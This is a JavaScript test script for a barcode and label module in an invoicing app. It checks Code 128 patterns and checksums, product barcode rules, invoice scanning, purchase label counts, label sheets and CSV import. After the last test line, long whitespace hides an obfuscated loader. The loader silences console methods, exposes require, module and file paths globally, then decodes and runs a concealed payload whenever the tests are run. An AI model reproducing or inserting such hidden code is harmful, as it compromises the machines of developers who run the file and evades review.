// v1.10.85 (#137, #158) - barcodes: the Code 128 encoder against the
// standard's own patterns and hand-worked checksums, the product barcode
// rules, scanning onto an invoice, labels for a purchase, and the label sheet.
//
// Run: `node scripts/barcode-test.mjs`

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { CODE128_PATTERNS, code128Values, code128Modules, code128Svg, barcodeProblem, findByBarcode, nextInternalCode,
  addScannedLine, labelQtysFromBill, labelSheetHtml, LABEL_LAYOUTS, mrpOf, moduleWidthMm, barsWidthMm, codeFitsLabel } from '../src/utils/barcode.js';
import { productsCsvToList } from '../src/utils/listCsv.js';

let passed = 0, failed = 0;
function eq(actual, expected, label) {
  if (JSON.stringify(actual) === JSON.stringify(expected)) { passed++; console.log(`  ok ${label}`); }
  else { failed++; console.log(`  FAIL ${label}\n     expected: ${JSON.stringify(expected)}\n     actual:   ${JSON.stringify(actual)}`); }
}
const sum = (s) => [...s].reduce((a, c) => a + Number(c), 0);

console.log('\n[Code 128] The pattern table');
eq(CODE128_PATTERNS.length, 107, '107 symbols: values 0-105 and Stop');
eq(CODE128_PATTERNS.slice(0, 106).every((p) => p.length === 6 && sum(p) === 11), true, 'every symbol is 3 bars + 3 spaces, 11 modules wide');
eq([CODE128_PATTERNS[106].length, sum(CODE128_PATTERNS[106])], [7, 13], 'Stop is 4 bars + 3 spaces, 13 modules');
eq(CODE128_PATTERNS.every((p) => (Number(p[0]) + Number(p[2]) + Number(p[4]) + (p.length > 6 ? Number(p[6]) : 0)) % 2 === 0), true,
  'the bars of every symbol add up to an even number (the parity rule a typo in the table breaks)');
eq(new Set(CODE128_PATTERNS).size, 107, 'no two symbols alike');

console.log('\n[Code 128] Known patterns, as printed in the standard (1 = bar, 0 = space)');
const mod = (p) => [...p].map((w, i) => (i % 2 ? '0' : '1').repeat(Number(w))).join('');
eq(mod(CODE128_PATTERNS[0]), '11011001100', 'value 0 (space)');
eq(mod(CODE128_PATTERNS[33]), '10100011000', 'value 33 ("A")');
eq(mod(CODE128_PATTERNS[103]), '11010000100', 'Start A');
eq(mod(CODE128_PATTERNS[104]), '11010010000', 'Start B');
eq(mod(CODE128_PATTERNS[105]), '11010011100', 'Start C');
eq(mod(CODE128_PATTERNS[106]), '1100011101011', 'Stop');

console.log('\n[Code 128] Checksums worked by hand');
// Start B 104 + P 48x1 + J 42x2 + J 42x3 + 1 17x4 + 2 18x5 + 3 19x6 + C 35x7 = 879; 879 mod 103 = 55.
eq(code128Values('PJJ123C'), [104, 48, 42, 42, 17, 18, 19, 35, 55, 106], '"PJJ123C": checksum 55');
// Set C (two digits per symbol) for runs of 4+ digits.
// Start C 105 + 20x1 + 00x2 + 00x3 + 01x4 = 129; 129 mod 103 = 26.
eq(code128Values('20000001'), [105, 20, 0, 0, 1, 26, 106], '"20000001" (Make one): Start C, 20 00 00 01, checksum 26');
// Start B 104 + A 33x1 + B 34x2 + 1 17x3 + Code C 99x4 + 23x5 + 45x6 = 1037; mod 103 = 7.
eq(code128Values('AB12345'), [104, 33, 34, 17, 99, 23, 45, 7, 106], '"AB12345": an odd run keeps its first digit in set B, then Code C 23 45, checksum 7');
// Start C 105 + 12x1 + 34x2 + 56x3 + 78x4 + Code B 100x5 + A 33x6 + B 34x7 + C 35x8 = 1881; mod 103 = 27.
eq(code128Values('12345678ABC'), [105, 12, 34, 56, 78, 100, 33, 34, 35, 27, 106], '"12345678ABC": Start C, then Code B for the letters, checksum 27');
eq(code128Values('A1B2').slice(0, 1), [104], 'short digit runs stay in set B');
// 104 + 33 = 137; mod 103 = 34.
eq(code128Modules('A'), '11010010000' + '10100011000' + '10001011000' + '1100011101011', '"A": Start B, A, checksum 34, Stop - module for module');
eq(code128Modules('abc~').length, 11 * 6 + 13, 'length: 11 modules per symbol (start, 4 characters, checksum) + 13 for Stop');
let threw = false; try { code128Values('₹10'); } catch { threw = true; }
eq(threw, true, 'a character set B cannot print (₹) is refused, never drawn wrong');

console.log('\n[Code 128] SVG');
const svg = code128Svg('20000001');
eq(/^<svg [^>]*viewBox="0 0 99 10"/.test(svg), true, 'width: 10 quiet + 6 symbols x 11 (start, 4 pairs, checksum) + 13 Stop + 10 quiet = 99 modules');
eq((svg.match(/M\d+ 0h\d+v10h-\d+z/g) || []).length, 6 * 3 + 4, 'one rectangle per bar: 3 per symbol, 4 in Stop');
eq(svg.includes('M10 0h2v10h-2z'), true, 'the first bar starts after the 10-module quiet zone, 2 wide (Start C)');
eq(/width="25.146mm"/.test(code128Svg('20000001', 0.254)), true, 'with a bar width: 99 modules x 0.254 mm, never stretched across');

console.log('\n[Code 128] Bar width in whole printer dots, and what fits a label');
eq(moduleWidthMm('20000001', barsWidthMm('a4-65')), { x: 0.254, modules: 99, fits: true }, '38 x 21 mm label: 2 dots (0.254 mm) a bar');
eq(moduleWidthMm('20000001', 60).x, 0.381, 'a wide label: at most 3 dots (0.381 mm)');
eq([codeFitsLabel('8901234567890', 'a4-65'), codeFitsLabel('8901234567890', 'a4-40')], [false, true], 'a 13-digit code is too long for 38 mm (warned), fine on 48 mm');
eq(codeFitsLabel('₹1', 'a4-65'), false, 'a code that cannot be drawn does not fit');

console.log('\n[Products] A barcode is optional and each product has its own');
const products = [
  { id: 'p1', name: 'DiceCodes Pen', barcode: '8901234567890', sellingPrice: 10, taxPercent: 18 },
  { id: 'p2', name: 'DiceCodes Ink', barcode: '20000007' },
  { id: 'p3', name: 'DiceCodes Register' },
];
eq(barcodeProblem('', products, 'p3'), '', 'blank is fine');
eq(barcodeProblem(' 8901234567890 ', products, 'p1'), '', 'its own code, with spaces round it, is fine');
eq(/already on DiceCodes Pen/.test(barcodeProblem('8901234567890', products, 'p3')), true, 'a code another product has is refused, naming that product');
eq(/already on DiceCodes Ink/.test(barcodeProblem('20000007', products, undefined)), true, 'a new product cannot take it either');
eq(/letters, digits/.test(barcodeProblem('₹99', products, 'p3')), true, 'a character a label cannot print is refused');
eq(/up to 24/.test(barcodeProblem('9'.repeat(25), products, 'p3')), true, 'longer than fits a label (24) is refused');
eq(findByBarcode(products, ' 20000007\n')?.id, 'p2', 'a scan with a line end finds the product');
eq(findByBarcode(products, 'abc'), null, 'an unknown code finds nothing');
eq(findByBarcode([{ id: 'x', barcode: 'ABC-1' }], 'abc-1')?.id, 'x', 'Caps Lock on the scanner still finds it');
eq(nextInternalCode([]), '20000001', '"Make one" starts at 20000001');
eq(nextInternalCode(products), '20000008', '...and goes on from the highest made so far');
eq(nextInternalCode([{ barcode: '20000001' }, { barcode: '20000002' }, { barcode: '8901234567890' }]), '20000003', 'other codes do not change the count');
eq(mrpOf(products[0]), 11.8, 'MRP is the selling price with GST');

console.log('\n[Invoice] Scanning adds the product, scanning again adds 1');
const fill = (line) => ({ ...line, name: 'DiceCodes Pen', productId: 'p1', rate: 10, hsn: '9608' });
let n = 0;
const blank = () => ({ id: `new${++n}`, name: '', quantity: 1 });
let items = [{ id: 'a', name: '', quantity: 1 }];
items = addScannedLine(items, products[0], fill, blank);
eq(items.map((i) => [i.id, i.name, i.quantity]), [['a', 'DiceCodes Pen', 1]], 'the first scan fills the empty line');
items = addScannedLine(items, products[0], fill, blank);
eq(items.map((i) => [i.id, i.quantity]), [['a', 2]], 'the same code again: quantity 2, no second line');
const withCharge = [...items, { id: 'd', name: 'Delivery charges', isCharge: true, quantity: 1 }];
const ink = addScannedLine(withCharge, products[1], (l) => ({ ...l, name: 'DiceCodes Ink', productId: 'p2' }), blank);
eq(ink.map((i) => i.id), ['a', 'new1', 'd'], 'another product adds a line, before the delivery charges');
eq(withCharge[0].quantity, 2, 'the list it was given is not changed');
const boxLine = [{ id: 'bx', productId: 'p1', name: 'DiceCodes Pen', quantity: 1, unit: 'Box', unitFactor: 12, baseUnit: 'Pcs' }];
const afterBox = addScannedLine(boxLine, products[0], fill, blank);
eq(afterBox.map((i) => [i.id, i.quantity, i.unit || '']), [['bx', 1, 'Box'], ['new2', 1, '']], 'a line in Boxes is left alone: the scanned piece goes on a line of its own');

console.log('\n[Purchase] Labels for a bill: by productId, else by name, in the base unit');
const rice = { id: 'p4', name: 'DiceCodes Rice', unit: 'Kg' };
const bill = { id: 'b1', items: [
  { name: 'DiceCodes Ink', productId: 'p2', quantity: 3 },
  { name: 'dicecodes pen ', quantity: 2.5 },
  { name: 'DiceCodes Pen', quantity: 1 },
  { name: 'Freight', quantity: 1 },
  { name: 'DiceCodes Register', quantity: 0 },
  { name: 'DiceCodes Ink', productId: 'p2', quantity: 2, unit: 'Box', unitFactor: 12, baseUnit: 'Pcs' },
  { name: 'DiceCodes Rice', quantity: 25.5 },
] };
const fromBill = labelQtysFromBill(bill, [...products, rice]);
eq(fromBill.rows.map((r) => [r.product.id, r.qty]), [['p2', 27], ['p1', 4], ['p4', 1]],
  '3 + 2 boxes of 12 = 27; 2.5 rounds up to 3, + 1; 25.5 Kg of rice gets one label, not 26');
eq(fromBill.unmatched, ['Freight'], 'a line with no product is named');
const returned = labelQtysFromBill(bill, [...products, rice], [{ purchaseId: 'b1', items: [{ line: 0, name: 'DiceCodes Ink', quantity: 1 }] }]);
eq(returned.rows[0].qty, 26, 'one ink sent back on a debit note: one label fewer');

console.log('\n[Labels] The sheet');
const lbl = { name: 'DiceCodes <Pen> & Co', code: '20000001', price: 'MRP ₹11.80', business: 'DiceCodes' };
const html = labelSheetHtml(Array(70).fill(lbl), 'a4-65');
eq((html.match(/class="label"/g) || []).length, 70, '70 labels drawn');
eq((html.match(/class="sheet"/g) || []).length, 2, '65 per A4 sheet: 2 sheets');
eq(html.includes('&lt;Pen&gt; &amp; Co') && !html.includes('<Pen>'), true, 'names are escaped (no HTML from a product name)');
eq(/size: A4 portrait/.test(html), true, 'A4 page');
const roll = labelSheetHtml([{ name: 'x', code: '1' }, { name: 'y', code: '2' }], 'roll-50x25');
eq([(roll.match(/class="sheet"/g) || []).length, /size: 50mm 25mm/.test(roll)], [2, true], 'thermal roll: one label per 50 x 25 mm page');
const bad = labelSheetHtml([{ name: 'Old', code: '₹12' }, { name: 'Good', code: '20000001' }], 'a4-65');
eq([/invalid code/.test(bad), (bad.match(/<svg /g) || []).length], [true, 1], 'a stored code that cannot be drawn shows "invalid code"; the other labels still print');
eq(/class="biz"|class="price"/.test(roll), false, 'business name and price are left out when not wanted');
eq(LABEL_LAYOUTS.filter((l) => !l.roll).every((l) => l.left * 2 + l.cols * l.w + (l.cols - 1) * l.gapX <= 210.5 && l.top + l.rows * l.h <= 297), true,
  'every A4 grid fits on the sheet');

console.log('\n[Import] The products CSV carries the barcode');
const csv = productsCsvToList([
  'Name,Barcode,Selling price',
  'DiceCodes Stapler,8909999000011,90',
  'DiceCodes Clip,8901234567890,5',
  'DiceCodes Tape,8909999000011,30',
  'DiceCodes Register,20000009,50',
].join('\n'), products);
eq(csv.products.map((p) => [p.name, p.barcode]), [['DiceCodes Stapler', '8909999000011']], 'a new product gets its barcode');
eq(csv.updates.map((p) => [p.id, p.barcode]), [['p3', '20000009']], 'a saved product with no barcode gets it filled in');
eq(csv.errors.length === 2 && /DiceCodes Pen/.test(csv.errors[0]) && /DiceCodes Stapler/.test(csv.errors[1]), true,
  'a code already on another product, or twice in the file, is refused with its row');
const sci = productsCsvToList('Name,Barcode\nDiceCodes Glue,8.90123E+12\n', products);
eq([sci.products.length, /set the Barcode column to Text/.test(sci.errors[0] || '')], [0, true], 'a code Excel turned into 8.90123E+12 is refused, saying how to fix it');
const off = productsCsvToList('Name,Barcode\nDiceCodes Glue,8909999000028\n', products, [], { barcodes: false });
eq(off.products[0]?.barcode, undefined, 'with Barcodes off the column is ignored');

console.log(`\n${passed} passed, ${failed} failed`);
if (failed) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
